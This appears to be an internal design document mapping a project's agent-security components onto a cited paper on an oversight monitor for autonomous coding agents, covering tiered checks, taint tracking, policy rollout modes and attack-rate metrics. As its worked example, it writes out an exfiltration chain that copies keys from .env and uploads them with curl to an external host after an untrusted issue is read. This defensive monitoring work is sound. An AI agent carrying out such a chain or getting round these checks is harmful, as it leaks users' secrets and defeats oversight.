# Security architecture — adopting DeepMind's Security Oversight Agent

Reference: Google DeepMind, *"A stateful neuro-symbolic security oversight agent for autonomous
coding agents"* (2026-12-16), https://deepmind.google/documents/63/SecurityOversightAgent.pdf

Our cop + auditor + brain map onto this paper almost one-to-one. This doc is the authoritative map;
the paper is the design basis.

## The three ideas we adopt verbatim

1. **Neuro-symbolic, three-tier cascade.** Evaluate every tool call through a strictest-wins circuit:
   - **Tier 1 — deterministic in-memory rules** (allowlists, protected paths, secret patterns; <1ms;
     hard constraints the LLM can never override). *Our cop's local DLP, made first-class.*
   - **Tier 2 — live environment checks** (verify URLs/packages/files without an LLM — shell AST
     parsing, Safe Browsing, deps.dev, host fs). *New to us; add it.*
   - **Tier 3 — targeted LLM checks** (only for unresolved semantic / intent / opaque-script cases).
     *Our Jev judge, narrowed to exactly this.*
   - Verdict: **DENY > ASK > ALLOW**, strictest-wins.
2. **Stateful Security State outside the model's context** (survives context compaction, cleared between
   sessions). Four stores, **no LLM writes to state**:
   - **Temporal Knowledge Graph (TKG) — taint lineage**: which resource derived from which, and how
     trust/sensitivity labels flow across turns (the `.env → summary.txt → curl upload` chain).
   - **Host State Index** — cwd, env, symlinks, created/modified files.
   - **User Intent Ledger** — authoritative human prompts and approvals.
   - **Denials & Quarantine** — blocked targets, retries, bypass attempts.
   → **This is our brain.** The brain kernel's hash-chained spine + trust tiers *is* the TKG; we add
   taint-lineage edges and the host-state/intent/denial ledgers.
3. **Declarative surface + policy bindings + rollout modes.**
   - **Security Surface Spec**: tool → primitive actions (read/write/execute/config/network) and
     resource labels (untrusted / sensitive / protected / external).
   - **Policy Bindings**: checks assigned to threat scopes (exfiltration, destructive ops,
     supply-chain, irreversible), each conditioned on the action + current state.
   - **Rollout modes per scope**: ENFORCE / LOG-ONLY (shadow) / OFF.
   → *Our `packages/policy-rules` becomes the manifest + bindings; LOG-ONLY is where the auditor
   starts before ENFORCE.*

## Hard guarantees (non-negotiable, from the paper)
- A **deterministic block is never overridden** by an LLM check — and, in our setting, not by the
  human either: the lever is changing *policy*, itself a logged, governed act.
- **LLM checks are read-only**: they cannot clear taint, erase denials, disable rules, or write state.
- **Denials log only** the refusal + quarantined target (no taint, no host writes); the target is
  quarantined so retries stay blocked.

## How this maps to our existing pieces
| SOA component | Ours |
|---|---|
| Tool-execution boundary | Rakazo's action gateway + our broker (every side effect crosses it) |
| Tool Annotation (parse/map, canonicalize, label) | cop `dlp.ts` + a new annotation layer (shell AST, MCP tool labeling) |
| Tier 1 deterministic | cop `dlp.ts` (allowlists, protected paths, secret patterns) |
| Tier 2 environment | **new** — URL/package/file verifiers (local, no LLM) |
| Tier 3 LLM | cop `judge.ts` (Jev) + Rakazo's built-in Jev auto-review |
| Security State (TKG + ledgers) | **brain** — nodes/edges + trust tiers + hash-chained spine, extended with taint-lineage edges |
| Product Manifest + Deployment Config | `packages/policy-rules` (+ a deployment config file) |
| Auditor (offline re-review) | our weighted-random hindsight re-review (complements the inline monitor) |
| Vault (JIT credentials) | Infisical JIT grants (Rakazo `SECRET_STORE=infisical`) — orthogonal but adjacent |

## The one thing we must build that we didn't have: taint lineage
Our DLP sees *"curl -d @summary.txt https://ext.io/log"* as a plain upload. Taint lineage sees that
`summary.txt` was written by `grep KEY .env | tee summary.txt` after `read(issue#42)` ingested an
untrusted source — so the upload is SENSITIVE + UNTRUSTED exfiltration. This is the single biggest
lift and the thing that makes the cop genuinely ours, not a re-skin of Rakazo's approvals.

## Metrics to hit (the paper's bar)
1.43% of live calls flagged (<1ms median deterministic, ~1s LLM); 98.8% of benign calls approved with
no drop in utility; adaptive-attack success roughly halved (18.2%→10.2%); red-team attack rate
~1.3%→0.45%.
